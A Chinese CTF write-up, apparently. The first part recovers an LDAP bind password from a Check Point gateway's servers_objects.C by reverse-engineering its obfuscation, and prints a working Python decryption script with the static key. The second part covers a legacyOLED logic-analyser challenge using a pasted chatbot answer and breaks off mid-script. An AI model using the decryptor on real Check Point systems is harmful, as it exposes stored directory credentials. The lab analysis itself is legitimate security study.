 19:28:03 5 N/A 1 accept 192.168.1.25 < LogId: <max_null>; ContextNum: <max_null>; OriginSicName: <max_null>; Subject: Object Manipulation; Operation: Create Object; client_ip: 192.168.1.25; Administrator: admin; Session name: admin@2025/10/17; Session UID: ed7a03a1-c6e4-489f-af68-f4e6ba912852; Uid: f6c59575-17af-4c5b-ba55-6bce5d95bb07; ObjectType: Host; ObjectName: Host_127.0.0.1; Ip Address: 127.0.0.1; SendToTrackerAsAdvancedAuditLog: 0; FieldsChanges: Comments: 'Object created automatically by Mobile Access wizard.'(+)IP Address: '127.0.0.1'(+)Name: 'Host_127.0.0.1'(+); Advanced Changes: (+); Logic Changes: Comments: 'Object created automatically by Mobile Access wizard.'(+)Ipaddr: '127.0.0.1'(+)Name: 'Host_127.0.0.1'(+); ProductName: SmartConsole; ProductFamily: Network;
 19:28:03 5 N/A 2 accept 192.168.1.25 < LogId: <max_null>; ContextNum: <max_null>; OriginSicName: <max_null>; Subject: Object Manipulation; Operation: Create Object; client_ip: 192.168.1.25; Administrator: admin; Session name: admin@2025/10/17; Session UID: ed7a03a1-c6e4-489f-af68-f4e6ba912852; Uid: 93f486c4-54bb-474e-9158-b2896ff2ec2b; ObjectType: Web Application; ObjectName: World_Clock; SendToTrackerAsAdvancedAuditLog: 0; FieldsChanges: Add link in the portal to application: 'Enable'(+)Application directory: '/clockApplication'(+)Application host: 'Host_127.0.0.1'(+)Application service: 'http', 'https'(+)Comments: 'Object created automatically by Mobile Access wizard.'(+)Name: 'World_Clock'(+)Any directory: 'Disable'(+)LinkDisplayName: 'World Clock'(+)LinkUrl: 'http://127.0.0.1/clockApplication/clock_application'(+); Advanced Changes: (+); Logic Changes: AnyDirectory: 'Disable'(+)Comments: 'Object created automatically by Mobile Access wizard.'(+)Directories: '/clockApplication'(+)Hosts: 'f6c59575-17af-4c5b-ba55-6bce5d95bb07'(+)LinkDisplayName: 'World Clock'(+)LinkUrl: 'http://127.0.0.1/clockApplication/clock_application'(+)Name: 'World_Clock'(+)Services: '97aeb3d4-9aea-11d5-bd16-0090272ccb30', '97aeb443-9aea-11d5-bd16-0090272ccb30'(+)UseApplicationLink: 'Enable'(+); ProductName: SmartConsole; ProductFamily: Network;
 19:28:03 5 N/A 3 accept 192.168.1.25 < LogId: <max_null>; ContextNum: <max_null>; OriginSicName: <max_null>; Subject: Object Manipulation; Operation: Create Object; client_ip: 192.168.1.25; Administrator: admin; Session name: admin@2025/10/17; Session UID: ed7a03a1-c6e4-489f-af68-f4e6ba912852; Uid: d19a3705-5366-4f3b-b4f4-d10961a1444d; ObjectType: Host; ObjectName: Host_192.168.1.4; Ip Address: 192.168.1.4; SendToTrackerAsAdvancedAuditLog: 0; FieldsChanges: Comments: 'Object created automatically by wizard.'(+)IP Address: '192.168.1.4'(+)Name: 'Host_192.168.1.4'(+); Advanced Changes: (+); Logic Changes: Comments: 'Object created automatically by wizard.'(+)Ipaddr: '192.168.1.4'(+)Name: 'Host_192.168.1.4'(+); ProductName: SmartConsole; ProductFamily: Network;
 19:28:03 5 N/A 4 accept 192.168.1.25 < LogId: <max_null>; ContextNum: <max_null>; OriginSicName: <max_null>; Subject: Object Manipulation; Operation: Create Object; client_ip: 192.168.1.25; Administrator: admin; Session name: admin@2025/10/17; Session UID: ed7a03a1-c6e4-489f-af68-f4e6ba912852; Uid: d476edd2-b746-4730-a3f7-d1883510ae73; ObjectType: LdapAccountUnit; ObjectName: qiangwangbei.com__AD; SendToTrackerAsAdvancedAuditLog: 0; FieldsChanges: Name: 'qiangwangbei.com__AD'(+)The AD domain name: 'qiangwangbei.com'(+)This account unit is used for AD query: 'Disable'(+)Branches: 'DC=qiangwangbei,DC=com'(+)EditableServer: '{9FC235E4-38B0-4106-AE46-6E00C5BC61E2}'(+)Impersonate LDAP V3 to support unicode: 'Enable'(+)LdapPolicy: 'Microsoft_AD'(+)LdapUsage: 'USER,CRL'(+)LoginDn: 'CN=qwb1 qwb1. qwb1,DC=qiangwangbei,DC=com'(+)Port: '389'(+)Priority: '5'(+)Server: 'Host_192.168.1.4'(+)Username: 'qwb1'(+); Advanced Changes: (+); Logic Changes: Branches: 'DC=qiangwangbei,DC=com'(+)DomainName: 'qiangwangbei.com'(+)EditableServer: '{9FC235E4-38B0-4106-AE46-6E00C5BC61E2}'(+)LdapPolicy: 'adf4f16a-1a82-46e9-bd74-60adac5f6963'(+)LdapServers[{9fc235e4-38b0-4106-ae46-6e00c5bc61e2}].ldapSslSettings: '95e7955e-5269-4894-becb-a903816addab'(+)LdapServers[{9fc235e4-38b0-4106-ae46-6e00c5bc61e2}].ldapSslSettings.port: '389'(+)LdapServers[{9fc235e4-38b0-4106-ae46-6e00c5bc61e2}].loginDn: 'CN=qwb1 qwb1. qwb1,DC=qiangwangbei,DC=com'(+)LdapServers[{9fc235e4-38b0-4106-ae46-6e00c5bc61e2}].priority: '5'(+)LdapServers[{9fc235e4-38b0-4106-ae46-6e00c5bc61e2}].server: 'd19a3705-5366-4f3b-b4f4-d10961a1444d'(+)LdapServers[{9fc235e4-38b0-4106-ae46-6e00c5bc61e2}].username: 'qwb1'(+)LdapUsage: 'USER,CRL'(+)Name: 'qiangwangbei.com__AD'(+)Supportunicode: 'Enable'(+)UseForAdQuery: 'Disable'(+); ProductName: SmartConsole; ProductFamily: Network;
 19:28:03 5 N/A 5 accept 192.168.1.25 < LogId: <max_null>; ContextNum: <max_null>; OriginSicName: <max_null>; Subject: Object Manipulation; Operation: Create Object; client_ip: 192.168.1.25; Administrator: admin; Session name: admin@2025/10/17; Session UID: ed7a03a1-c6e4-489f-af68-f4e6ba912852; Uid: 85e0d2ef-5d72-4525-b447-e873320ce8ba; ObjectType: AdGroup; ObjectName: ad_group_Account_Operators; SendToTrackerAsAdvancedAuditLog: 0; FieldsChanges: Display Name: 'Account Operators'(+)Name: 'ad_group_Account_Operators'(+)Au: 'qiangwangbei.com__AD'(+)Branch: 'DC=qiangwangbei,DC=com'(+)CpmiDisplayName: 'Account Operators'(+)Dn: 'CN=Account Operators,CN=Builtin,DC=qiangwangbei,DC=com'(+)GroupName: 'Members can administer domain user and group accounts'(+)HashedDn: 'A4-CB-28-16-98-97-18-27-FD-FA-BE-00-F6-10-93-4F'(+)LdapGroupname: 'CN=Account Operators'(+)Sid: 'AQIAAAAAAAUgAAAAJAIAAA=='(+)SubtreePrefix: 'CN=Builtin'(+)Tooltiptext: '<B>Domain: QIANGWANGBEI.COM</B>(+)Group Name: Account Operators(+)Full Name/Description: Members can administer domain user and group accounts'(+); Advanced Changes: (+); Logic Changes: Au: 'd476edd2-b746-4730-a3f7-d1883510ae73'(+)Branch: 'DC=qiangwangbei,DC=com'(+)CpmiDisplayName: 'Account Operators'(+)DisplayName: 'Account Operators'(+)Dn: 'CN=Account Operators,CN=Builtin,DC=qiangwangbei,DC=com'(+)GroupName: 'Members can administer domain user and group accounts'(+)HashedDn: 'A4-CB-28-16-98-97-18-27-FD-FA-BE-00-F6-10-93-4F'(+)LdapGroupname: 'CN=Account Operators'(+)Name: 'ad_group_Account_Operators'(+)Sid: 'AQIAAAAAAAUgAAAAJAIAAA=='(+)SubtreePrefix: 'CN=Builtin'(+)Tooltiptext: '<B>Domain: QIANGWANGBEI.COM</B>(+)Group Name: Account Operators(+)Full Name/Description: Members can administer domain user and group accounts'(+); ProductName: SmartConsole; ProductFamily: Network;
 19:28:03 5 N/A 6 accept 192.168.1.25 < LogId: <max_null>; ContextNum: <max_null>; OriginSicName: <max_null>; Subject: Object Manipulation; Operation: Modify Object; client_ip: 192.168.1.25; Administrator: admin; Session name: admin@2025/10/17; Session UID: ed7a03a1-c6e4-489f-af68-f4e6ba912852; Uid: ab7efd6b-aee6-4d4e-bbf1-c313f6f88aa8; ObjectType: Gateway; ObjectName: gw-qwb; Ip Address: 192.168.1.157; SendToTrackerAsAdvancedAuditLog: 0; FieldsChanges: Always send alerts to: Added 'gw-qwb'(+)Always send logs to: Added 'gw-qwb'(+)Authentication Methods List: Added 'SIGNATURES'(+)Certificate Authority: 'internal_ca'(+)Certificate Status: 'SIGNED'(+)DN: 'CN=gw-qwb VPN Certificate,O=gw-qwb..84din8'(+)Data integrity support list: Added 'MD5,SHA1,SHA256'(+)Direct Certificate Authority: 'internal_ca'(+)Enable Endpoint Connect Client: 'Enable'(+)Encryption Methods List: Added 'DES,D3DES,CAST,AES_MINUS_256'(+)Gateway Certificate: 'defaultCert'(+)Generated by Auto Enrollment: 'Enable'(+)Hardware: Changed from 'Open server' to 'software'(+)IP Addresses Assignment Offer: Changed from 'NEVER' to 'ALWAYS'(+)IP Addresses Pool: 'CP_default_Office_Mode_addresses_pool'(+)IPSec VPN: Changed from 'Disable' to 'Enable'(+)Indicate that SmartEvent Intro Correlation Unit is installed.: Changed from 'Disable' to 'Enable'(+)Public Key Matching Criteria: Changed to 'Any'(+)SmartReporter: Changed from 'Enable' to 'Disable'(+)Support Check Point Secure Client Mobile: 'Enable'(+)TCP Tunneling Active (Visitor Mode): 'Disable'(+)User Logs Servers and Masters Definitions: Changed from 'Disable' to 'Enable'(+)AuthScheme: 'USER_PASS', 'CERTIFICATE'(+)Connectra: Changed from 'Disable' to 'Enable'(+)DisplayString: 'vpn', 'ssl_vpn', 'mobile_realm', 'active_sync_realm', 'mobile_android_bc'(+)InternalPort: '8881', '8882', '444', '8991', '8082'(+)IpAddress: '192.168.1.157', '0.0.0.0'(+)Local GUI portal title: 'Check Point Mobile'(+)MainUrl: 'https://192.168.1.157/sslvpn', 'https://192.168.1.157/SNX', 'https://192.168.1.157/Microsoft-Server-ActiveSync', 'https://192.168.1.157/', 'https://192.168.1.157/_cpmobile', 'https://0.0.0.0/clients', 'https://192.168.1.157/saml-vpn', 'https://192.168.1.157/smartview'(+)PortalAccess: 'ALL_INTERFACES', 'RULE_BASE'(+)PortalName: 'sslvpn', 'SNX', 'ActiveSync', 'SecurePlatform', 'CPMobile', 'clients', 'saml-vpn', 'SmartView'(+)Synchronize the web UI port from the gw installation with SecurePlatform URL: Changed from 'Disable' to 'Enable'(+); Advanced Changes: @PKI Sign Key: 'b0c7dd819e9d8e7e47729087'(+)@pki-host-cert-set: 'Enable'(+)Portal Priority: '1', '10'(+); Logic Changes: AdvancedVoipConfig: 'b98b2a0f-5287-4c1e-a0af-c940ce8874a4'(+)ApplianceType: Changed from 'Open server' to 'software'(+)Certificates[{1b52b45b-ae9a-4320-ad77-b055e271af9e}].ca: '3c5487ca-e9b7-3f46-8a58-70ab48e009f5'(+)Certificates[{1b52b45b-ae9a-4320-ad77-b055e271af9e}].directCa: '3c5487ca-e9b7-3f46-8a58-70ab48e009f5'(+)Certificates[{1b52b45b-ae9a-4320-ad77-b055e271af9e}].dn: 'CN=gw-qwb VPN Certificate,O=gw-qwb..84din8'(+)Certificates[{1b52b45b-ae9a-4320-ad77-b055e271af9e}].generatedByAutoEnrollment: 'Enable'(+)Certificates[{1b52b45b-ae9a-4320-ad77-b055e271af9e}].pkisignkey: 'b0c7dd819e9d8e7e47729087'(+)Certificates[{1b52b45b-ae9a-4320-ad77-b055e271af9e}].poundPkiHostCertSet: 'Enable'(+)Certificates[{1b52b45b-ae9a-4320-ad77-b055e271af9e}].status: 'SIGNED'(+)Connectra: Changed from 'Disable' to 'Enable'(+)ConnectraSettings: 'ab7efd6b-aee6-4d4e-bbf1-c313f6f88aa8'(+)ConnectraSettings.portalCustomization.portalTcpt.active: 'Disable'(+)ConnectraSettings.portalCustomization.titleOfThePortal: 'Check Point Mobile'(+)FirewallSetting: 'ab7efd6b-aee6-4d4e-bbf1-c313f6f88aa8'(+)FirewallSetting.ipAssignmentOffer: Changed from 'NEVER' to 'ALWAYS'(+)FirewallSetting.ipAssignmentSettings: 'ab7efd6b-aee6-4d4e-bbf1-c313f6f88aa8'(+)FirewallSetting.ipAssignmentSettings.omIppool: 'bf4e39f1-3432-48a3-b72b-f905af834c65'(+)FloodgateSetting: 'ab7efd6b-aee6-4d4e-bbf1-c313f6f88aa8'(+)IdentityAwareBlade: 'f8409e7e-85b7-4dbe-baa9-d4555662d370'(+)Interfaces[{8c9fb927-f20d-4a47-9a79-69aec7d794ae}].security: '8c9fb927-f20d-4a47-9a79-69aec7d794ae'(+)IpsEventCorrelator: Changed from 'Disable' to 'Enable'(+)LogServers.sendAlertsTo: Added 'ab7efd6b-aee6-4d4e-bbf1-c313f6f88aa8'(+)LogServers.sendLogsTo: Added 'ab7efd6b-aee6-4d4e-bbf1-c313f6f88aa8'(+)Portals[{03af0e8f-7b57-44f4-9c9f-2e7fbc18d5d7}].internalPort: '444'(+)Portals[{03af0e8f-7b57-44f4-9c9f-2e7fbc18d5d7}].ipAddress: '0.0.0.0'(+)Portals[{03af0e8f-7b57-44f4-9c9f-2e7fbc18d5d7}].mainUrl: 'https://0.0.0.0/clients'(+)Portals[{03af0e8f-7b57-44f4-9c9f-2e7fbc18d5d7}].portalAccess: 'ALL_INTERFACES'(+)Portals[{03af0e8f-7b57-44f4-9c9f-2e7fbc18d5d7}].portalName: 'clients'(+)Portals[{2c487abb-e02e-4529-9911-4d55f92c192f}].internalPort: '8991'(+)Portals[{2c487abb-e02e-4529-9911-4d55f92c192f}].ipAddress: '192.168.1.157'(+)Portals[{2c487abb-e02e-4529-9911-4d55f92c192f}].mainUrl: 'https://192.168.1.157/saml-vpn'(+)Portals[{2c487abb-e02e-4529-9911-4d55f92c192f}].portalAccess: 'ALL_INTERFACES'(+)Portals[{2c487abb-e02e-4529-9911-4d55f92c192f}].portalName: 'saml-vpn'(+)Portals[{3191f37f-9af4-424c-bb1c-f1824ff830bc}].internalPort: '8881'(+)Portals[{3191f37f-9af4-424c-bb1c-f1824ff830bc}].ipAddress: '192.168.1.157'(+)Portals[{3191f37f-9af4-424c-bb1c-f1824ff830bc}].mainUrl: 'https://192.168.1.157/sslvpn'(+)Portals[{3191f37f-9af4-424c-bb1c-f1824ff830bc}].portalAccess: 'ALL_INTERFACES'(+)Portals[{3191f37f-9af4-424c-bb1c-f1824ff830bc}].portalName: 'sslvpn'(+)Portals[{3191f37f-9af4-424c-bb1c-f1824ff830bc}].priority: '1'(+)Portals[{78628fc7-35e3-4b85-8c21-a25cb5c35bce}].internalPort: '8881'(+)Portals[{78628fc7-35e3-4b85-8c21-a25cb5c35bce}].ipAddress: '192.168.1.157'(+)Portals[{78628fc7-35e3-4b85-8c21-a25cb5c35bce}].mainUrl: 'https://192.168.1.157/Microsoft-Server-ActiveSync'(+)Portals[{78628fc7-35e3-4b85-8c21-a25cb5c35bce}].portalAccess: 'ALL_INTERFACES'(+)Portals[{78628fc7-35e3-4b85-8c21-a25cb5c35bce}].portalName: 'ActiveSync'(+)Portals[{cc11b740-0ca0-469b-aebd-e35d28cd5c97}].internalPort: '8881'(+)Portals[{cc11b740-0ca0-469b-aebd-e35d28cd5c97}].ipAddress: '192.168.1.157'(+)Portals[{cc11b740-0ca0-469b-aebd-e35d28cd5c97}].mainUrl: 'https://192.168.1.157/SNX'(+)Portals[{cc11b740-0ca0-469b-aebd-e35d28cd5c97}].portalAccess: 'ALL_INTERFACES'(+)Portals[{cc11b740-0ca0-469b-aebd-e35d28cd5c97}].portalName: 'SNX'(+)Portals[{e5cb8aa7-14d3-47d9-88b4-b719da417083}].internalPort: '8882'(+)Portals[{e5cb8aa7-14d3-47d9-88b4-b719da417083}].ipAddress: '192.168.1.157'(+)Portals[{e5cb8aa7-14d3-47d9-88b4-b719da417083}].mainUrl: 'https://192.168.1.157/'(+)Portals[{e5cb8aa7-14d3-47d9-88b4-b719da417083}].portalAccess: 'RULE_BASE'(+)Portals[{e5cb8aa7-14d3-47d9-88b4-b719da417083}].portalName: 'SecurePlatform'(+)Portals[{e5cb8aa7-14d3-47d9-88b4-b719da417083}].priority: '10'(+)Portals[{e6ae8262-a829-472d-bcfc-9ce019be12a0}].internalPort: '8082'(+)Portals[{e6ae8262-a829-472d-bcfc-9ce019be12a0}].ipAddress: '192.168.1.157'(+)Portals[{e6ae8262-a829-472d-bcfc-9ce019be12a0}].mainUrl: 'https://192.168.1.157/smartview'(+)Portals[{e6ae8262-a829-472d-bcfc-9ce019be12a0}].portalAccess: 'ALL_INTERFACES'(+)Portals[{e6ae8262-a829-472d-bcfc-9ce019be12a0}].portalName: 'SmartView'(+)Portals[{fcb5ba01-4ead-4d41-9e4f-b9f14aec8909}].internalPort: '8881'(+)Portals[{fcb5ba01-4ead-4d41-9e4f-b9f14aec8909}].ipAddress: '192.168.1.157'(+)Portals[{fcb5ba01-4ead-4d41-9e4f-b9f14aec8909}].mainUrl: 'https://192.168.1.157/_cpmobile'(+)Portals[{fcb5ba01-4ead-4d41-9e4f-b9f14aec8909}].portalAccess: 'ALL_INTERFACES'(+)Portals[{fcb5ba01-4ead-4d41-9e4f-b9f14aec8909}].portalName: 'CPMobile'(+)RealmsForBlades[{1d10be23-de41-42f6-bfa2-14bcf6690262}].authentication.authSchemes[{499ee73a-2089-4a55-8a66-03b4ea3a15a0}].authScheme: 'USER_PASS'(+)RealmsForBlades[{1d10be23-de41-42f6-bfa2-14bcf6690262}].displayString: 'active_sync_realm'(+)RealmsForBlades[{52a41d3c-03e1-42fc-b276-796b303aa7d5}].authentication.authSchemes[{5ab27b0b-861d-4385-9cf5-301b1f670260}].authScheme: 'USER_PASS'(+)RealmsForBlades[{52a41d3c-03e1-42fc-b276-796b303aa7d5}].authentication.authSchemes[{6c240672-dc03-4299-ab05-5e132aa1eaee}].authScheme: 'CERTIFICATE'(+)RealmsForBlades[{52a41d3c-03e1-42fc-b276-796b303aa7d5}].authentication.authSchemes[{6c240672-dc03-4299-ab05-5e132aa1eaee}].certificateParsingRules: 'be0ed83f-d6f3-4a80-bcc2-5fb3b6667162'(+)RealmsForBlades[{52a41d3c-03e1-42fc-b276-796b303aa7d5}].displayString: 'mobile_android_bc'(+)RealmsForBlades[{616d838b-127a-46e0-b309-90b6572ca3a3}].authentication.authSchemes[{26d2abd7-bf9f-4bd0-a900-25235559b91f}].authScheme: 'USER_PASS'(+)RealmsForBlades[{616d838b-127a-46e0-b309-90b6572ca3a3}].displayString: 'ssl_vpn'(+)RealmsForBlades[{83756efd-847f-4e31-b076-2f367c09a082}].authentication.authSchemes[{26d2abd7-bf9f-4bd0-a900-25235559b91f}].authScheme: 'USER_PASS'(+)RealmsForBlades[{83756efd-847f-4e31-b076-2f367c09a082}].displayString: 'mobile_realm'(+)RealmsForBlades[{e2c4713e-c4a8-4098-a671-800123719968}].displayString: 'vpn'(+)ReportingServer: Changed from 'Enable' to 'Disable'(+)Snmp: 'ab7efd6b-aee6-4d4e-bbf1-c313f6f88aa8'(+)SyncWebUiPortWithGwFlag: Changed from 'Disable' to 'Enable'(+)UseLoggersAndMasters: Changed from 'Disable' to 'Enable'(+)Vpn: 'ab7efd6b-aee6-4d4e-bbf1-c313f6f88aa8'(+)Vpn.ike: 'ab7efd6b-aee6-4d4e-bbf1-c313f6f88aa8'(+)Vpn.ike.isakmpEncmethods: Added 'DES,D3DES,CAST,AES_MINUS_256'(+)Vpn.ike.isakmpHashmethods: Added 'MD5,SHA1,SHA256'(+)Vpn.isakmpAllowedCert: Changed to 'Any'(+)Vpn.isakmpAuthmethods: Added 'SIGNATURES'(+)Vpn.sslNe: '48332028-5cc8-4b92-ba5b-a807f0bc44b3'(+)Vpn.sslNe.gwCertificate: 'defaultCert'(+)Vpn.sslNe.neoEnable: 'Enable'(+)Vpn.vpnClientsSettingsForGateway: '6bb89803-acb2-4720-a7b6-8c274d039fa2'(+)Vpn.vpnClientsSettingsForGateway.endpointVpnClientSettings: '3b76983f-461d-cd4d-96c2-a1a4730f22c9'(+)Vpn.vpnClientsSettingsForGateway.endpointVpnClientSettings.endpointVpnEnable: 'Enable'(+)Vpn1: Changed from 'Disable' to 'Enable'(+); ProductName: SmartConsole; ProductFamily: Network;
 19:28:03 5 N/A 7 accept 192.168.1.25 < LogId: <max_null>; ContextNum: <max_null>; OriginSicName: <max_null>; Subject: Object Manipulation; Operation: Modify Object; client_ip: 192.168.1.25; Administrator: admin; Session name: admin@2025/10/17; Session UID: ed7a03a1-c6e4-489f-af68-f4e6ba912852; Uid: 628a5596-9bc7-4250-8337-b8c9f0046069; ObjectType: SrCommunity; ObjectName: RemoteAccess; SendToTrackerAsAdvancedAuditLog: 0; FieldsChanges: Participant Gateways: Added 'gw-qwb'(+); Advanced Changes: (+); Logic Changes: ParticipantGateways: Added 'ab7efd6b-aee6-4d4e-bbf1-c313f6f88aa8'(+); ProductName: SmartConsole; ProductFamily: Network;
 19:28:03 5 N/A 8 accept 192.168.1.25 < LogId: <max_null>; ContextNum: <max_null>; OriginSicName: <max_null>; Subject: Object Manipulation; Operation: Modify Object; client_ip: 192.168.1.25; Administrator: admin; Session name: admin@2025/10/17; Session UID: ed7a03a1-c6e4-489f-af68-f4e6ba912852; Uid: b68be043-4634-4452-b2ae-caf05ca933a8; ObjectType: ConnectraAuthorizationPolicy; ObjectName: connectra_authorization_policy; SendToTrackerAsAdvancedAuditLog: 0; FieldsChanges: Application: Added 'World_Clock'(+)Icon: Changed from 'General/globalsNa' to 'Unknown'(+)Install On: Added 'gw-qwb'(+)User Group: Added 'ad_group_Account_Operators'(+)Comment: 'Rule created automatically by Mobile Access wizard.'(+); Advanced Changes: (+); Logic Changes: ConnectraAuthorizationRules[{e866f25a-60a8-489d-bd77-8fa5b5127309}].applications: Added '93f486c4-54bb-474e-9158-b2896ff2ec2b'(+)ConnectraAuthorizationRules[{e866f25a-60a8-489d-bd77-8fa5b5127309}].comment: 'Rule created automatically by Mobile Access wizard.'(+)ConnectraAuthorizationRules[{e866f25a-60a8-489d-bd77-8fa5b5127309}].installOn: Added 'ab7efd6b-aee6-4d4e-bbf1-c313f6f88aa8'(+)ConnectraAuthorizationRules[{e866f25a-60a8-489d-bd77-8fa5b5127309}].userGroups: Added '85e0d2ef-5d72-4525-b447-e873320ce8ba'(+)Icon: Changed from 'General/globalsNa' to 'Unknown'(+); ProductName: SmartConsole; ProductFamily: Network;
 19:28:03 5 N/A 9 accept 192.168.1.25 < LogId: <max_null>; ContextNum: <max_null>; OriginSicName: <max_null>; Subject: Revision Control; Operation: Publish; client_ip: 192.168.1.25; Administrator: admin; Session name: admin@2025/10/17; Session UID: ed7a03a1-c6e4-489f-af68-f4e6ba912852; SendToTrackerAsAdvancedAuditLog: 0; FieldsChanges: 8 Objects were changed; ProductName: SmartConsole; ProductFamily: Network;
 19:28:51 5 N/A 1 accept 192.168.1.157 < LogId: <max_null>; ContextNum: <max_null>; OriginSicName: <max_null>; ObjectName: gw-qwb; ObjectType: firewall_application; ObjectTable: applications; Operation: Install Policy; Uid: {2CF66B80-616F-49C1-A7C1-89EAC7C0C12D}; Administrator: admin; Machine: 192.168.1.25; FieldsChanges: ; session_id: ; Subject: Policy Installation; Audit Status: Success; Additional Info: Access Control Policy : Standard; Operation Number: 7; Customer_Name: ; CMA_Name: ; MDS_Name: ; client_ip: 192.168.1.25; admin_level: ; ProductName: SmartConsole; ProductFamily: Network;
```

远程搭建sslvpn的时候有开启域，那么口令大概就是域的账号密码

本地路由器同样建一个域，grep搜索qwb1可以搜到文件名。

读取文件：/var/opt/CPsuite-R81.20/fw1/database/servers_objects.C

```
:ldap_servers (
 : (
 :ldap_use_cert_auth (false)
 :login_password (5d5b4d42424e3e292e174a3c315c4d18793c2142657223174a2062601a3c23275625433375391939702b41)
 :username (qwb1)
...
```

那么问题来了，这是什么甜熔渣加密？ 去已经搭建好的本地路由器镜像上查找相关函数

```
cd /opt
[Expert@gw-f1eb4c:0]# find . -name '*ldap*.so' -exec grep 'login_password' {} \;
Binary file ./CPshrd-R81.20/lib/libcpldapcl.so matches
```

逆向 libcpldapcl.so SLdapBindParams::Load 得到

```
ObscuredValue = (const char *)cpLdapFwSetGetObscuredValue(a2, "login_password", 0);
```

继续追踪 cpLdapFwSetGetObscuredValue

顺路看看这个路由器的windows客户端（搭建本地靶机时sslvpn必须用这个客户端开启，网页版不行）：

```
$ grep -r 'cpLdapFwSetGetObscuredValue'
grep: cpldapcl.dll: binary file matches
grep: cpldapmainutil.dll: binary file matches
```

显然cpldapmainutil.dll就是libcpldapcl.so的windows版本，所以看另一个cpldapcl.dll

逆向cpLdapFwSetGetObscuredValue得到 obscure_au_pw(byte_1000EB78, 0, v6); 在objlib.dll里

逆向objlib.dll obscure_au_pw 得到一个字符串

```
"ModifiedFwPropertySheetWithOKTheSheetIDS_LDAP_AU_PROPERTIESNULL0FW_WP_OBJECTS"
```

github搜索字符串可以搜索得到 https://gist.github.com/rxwx/47cab53bb867e4b631685af62db335e8

把'11TRAC'的检验去掉即可用来解密ldap

```
import io
import sys
import string

KEY_STR = 'ModifiedFwPropertySheetWithOKTheSheetIDS_LDAP_AU_PROPERTIESNULL0FW_WP_OBJECTS'

def get_byte(x):
 c = ord(chr(x).lower())
 if ((c - 0x30) & 255) < 10:
 retval = c - 0x30
 elif ((c + 0x9f) & 255) < 6:
 retval = c - 0x57
 else:
 retval = 0xff
 return retval & 0xff

def inner_decode(data):
 pair = [0, 0]
 dec = 0
 i = 0
 while i < 2:
 if data[i] == 0 or \
 chr(data[i]) not in string.hexdigits:
 break
 c = get_byte(data[i])
 pair[i] = c
 i += 1

 if i == 0:
 i = -1
 if i == 2:
 dec = pair[0] * 0x10 + pair[1]
 if i == 1:
 dec = pair[0]
 return i, dec

def decode(data):
 if len(data) % 2:
 print ('Unable to decode odd-length string')
 return None
 inbuf = io.BytesIO(data)
 outbuf = b''
 while inbuf.tell() != len(data):
 ret, dec = inner_decode(inbuf.read(2))
 if ret < 0:
 return None
 outbuf += bytes([dec])
 return outbuf[::-1]

def decrypt(enc):
 dec = ''
 for i, x in enumerate(enc):
 k = ord(KEY_STR[i % len(KEY_STR)])
 dec += chr(x ^ (k - 0x20))
 return dec.encode()

if __name__ == '__main__':
 inbuf = b'5d5b4d42424e3e292e174a3c315c4d18793c2142657223174a2062601a3c23275625433375391939702b41'

 decoded = decode(inbuf)
 if decoded is not None:
 decrypted = decrypt(decoded)
 print (decrypted.decode())
```

## legacyOLED

https://ichunqiu-fujian.oss-cn-beijing.aliyuncs.com/ba5ab86a661f0c8904d5bd2d6732cbd4/legacyOLED_8538f2ce222f4af0dd871c323352013b.zip

sr文件，用下面这个程序看。

暂时无法在飞书文档外展示此内容

```
根据题目名“legacyOLED”和提供的.sr文件（PulseView逻辑分析仪文件），可能的考点涉及从OLED显示设备的通信协议中提取和解码数据，以找到隐藏的flag。OLED（有机发光二极管）显示通常使用SPI、I2C或UART等协议进行数据传输，在CTF题目中，这些数据可能包含文本或图像形式的flag。

以下是解决此类题目的常见步骤和方法：

### 1. **识别通信协议**
 - 使用PulseView打开.sr文件，查看信号通道（通常有多条数字信号线）。
 - 常见的OLED协议：
 - **SPI**（串行外设接口）：查找SCK（时钟）、MOSI（主出从入）、CS（片选）等信号线。SPI是OLED显示最常用的协议。
 - **I2C**（Inter-Integrated Circuit）：查找SCL（时钟）和SDA（数据）线。
 - **UART**（通用异步收发传输器）：查找TX（发送）和RX（接收）线，但OLED较少使用UART。
 - 在PulseView中，通过菜单栏的“解码器”添加相应的协议解码器（如SPI、I2C），并指定正确的信号通道。

### 2. **解码数据**
 - 一旦协议被识别，使用解码器解析信号，提取传输的数据字节。
 - 数据可能以十六进制或二进制形式显示。关注连续的数据流，特别是从CS（片选）激活开始的数据段。
 - 如果协议是SPI，注意数据字节通常是在SCK的上升沿或下降沿采样（根据模式设置）。

### 3. **解释数据内容**
 - **文本数据**：如果传输的是ASCII字符，直接将字节转换为ASCII字符串，可能包含flag。例如，数据可能对应OLED上显示的文本。
 - **图像数据**：如果传输的是像素数据，需要重建图像。常见OLED分辨率如128x64像素，每个像素用1位表示（0关，1开）。数据按行或列传输，每个字节代表8个像素。需要将字节数组转换为位图，并使用图像处理工具（如Python的PIL库）显示。
 - 例如，数据可能按页（page）或列（column）组织，具体取决于OLED控制器（如SSD1306）。
 - **自定义编码**：数据可能经过编码（如Base64、二进制编码），需要进一步解码。

### 4. **寻找flag**
 - 检查解码后的文本中是否包含flag格式（如`flag{...}`或CTF常见的其他格式）。
 - 如果数据是图像，视觉检查图像是否显示flag文本或二维码等。
 - 如果数据量大，可能需要对数据流进行过滤或搜索关键字节。

### 5. **工具和脚本**
 - 除了PulseView，可以使用Python脚本处理提取的数据。例如，使用`pyserial`或`bitstring`库解析数据。
 - 对于图像重建，示例Python代码：
 ```python
 from PIL import Image
 # 假设data是提取的字节列表，宽度128像素，高度64像素
 width = 128
 height = 64
 image = Image.new('1', (width, height))
 pixels = []
 for byte in data:
 bits = bin(byte)[2:].zfill(8)
 pixels.extend([int(bit) for bit in bits])
 # 调整数据布局（根据OLED数据顺序）
 image.putdata(pixels)
 image.show()
 ```

### 示例考点
- **SPI数据流提取**：从MOSI线提取字节序列，直接转换为ASCII。
- **I2C地址与数据**：识别OLED的I2C地址（通常0x3C或0x3D），然后提取数据包。
- **图像像素映射**：数据可能以非标准方式排列（如垂直映射），需要调整才能正确显示。

如果没有实际文件，建议在PulseView中尝试不同协议解码器，并导出数据进行分析。遇到困难时，查看CTF题目的提示或讨论区，可能涉及特定OLED控制器或自定义协议。

最终，flag可能以文本形式隐藏在传输的数据中，或需要通过图像重建才能看到。
```

就是I2C

懒得分析了，直接文件丢给gpt，让他分析，让他写脚本。

gpt连接： https://chatgpt.com/share/68f3a3aa-6ba4-8006-b057-6268bdd5db08，不确定能不能放问哈，出题人审阅看截图也行 。

基于他给的脚本改一下，

```
#!/usr/bin/env python3
"""
Extract multiple screen images from a Sigrok Saleae logic capture (.sr).

This script reads a ``.sr`` (Sigrok session) file, decodes the raw
